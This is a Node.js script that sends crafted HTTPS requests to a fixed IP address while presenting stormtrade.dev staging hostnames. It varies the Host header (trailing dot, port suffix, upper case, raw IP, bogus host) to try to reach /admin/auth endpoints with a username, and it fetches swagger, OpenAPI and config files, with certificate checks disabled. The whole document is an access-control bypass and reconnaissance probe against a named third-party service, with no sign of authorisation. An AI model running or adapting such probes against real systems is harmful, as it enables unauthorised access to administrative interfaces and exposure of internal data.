const https=require('https');
function req(tag,host,path,hosthdr,body){
 return new Promise(res=>{
  const data=body?JSON.stringify(body):null;
  const opt={hostname:'160.202.131.221',port:443,path:path,method:body?'POST':'GET',servername:host,headers:{'user-agent':'Mozilla/5.0'},rejectUnauthorized:false,timeout:20000};
  if(hosthdr)opt.headers['host']=hosthdr;
  if(data){opt.headers['content-type']='application/json';opt.headers['content-length']=Buffer.byteLength(data);}
  const r=https.request(opt,x=>{let b='';x.on('data',c=>b+=c);x.on('end',()=>{console.log('RES',tag,'STATUS',x.statusCode,'LEN',b.length,'BODY',b.slice(0,160).replace(/\n/g,' '));res();});});
  r.on('timeout',()=>{console.log('RES',tag,'TIMEOUT');r.destroy();res();});
  r.on('error',e=>{console.log('RES',tag,'ERR',String(e).slice(0,120));res();});
  if(data)r.write(data);r.end();
 });
}
(async()=>{
 await req('named','api.upscale.stormtrade.dev','/admin/auth',null,{username:'nibel123'});
 await req('traildot','api.upscale.stormtrade.dev','/admin/auth','api.upscale.stormtrade.dev.',{username:'nibel123'});
 await req('port','api.upscale.stormtrade.dev','/admin/auth','api.upscale.stormtrade.dev:443',{username:'nibel123'});
 await req('upper','api.upscale.stormtrade.dev','/admin/auth','API.UPSCALE.STORMTRADE.DEV',{username:'nibel123'});
 await req('iphdr','api.upscale.stormtrade.dev','/admin/auth','160.202.131.221',{username:'nibel123'});
 await req('defaulthost','api.upscale.stormtrade.dev','/admin/auth','nonexistent.invalid',{username:'nibel123'});
 await req('stage_api_admin','api.stage.stormtrade.dev','/api/admin/auth','api.stage.stormtrade.dev',{username:'nibel123'});
 await req('stage_api_admin2','api.stage.stormtrade.dev','/admin/auth','api.stage.stormtrade.dev',{username:'nibel123'});
 await req('stage_swagger','api.stage.stormtrade.dev','/api/api-docs/swagger-ui-init.js','api.stage.stormtrade.dev',null);
 await req('stage_openapi','api.stage.stormtrade.dev','/api/openapi.json','api.stage.stormtrade.dev',null);
 await req('stage_config','api.stage.stormtrade.dev','/api/config','api.stage.stormtrade.dev',null);
 await req('stage_root_api','api.stage.stormtrade.dev','/api','api.stage.stormtrade.dev',null);
})();
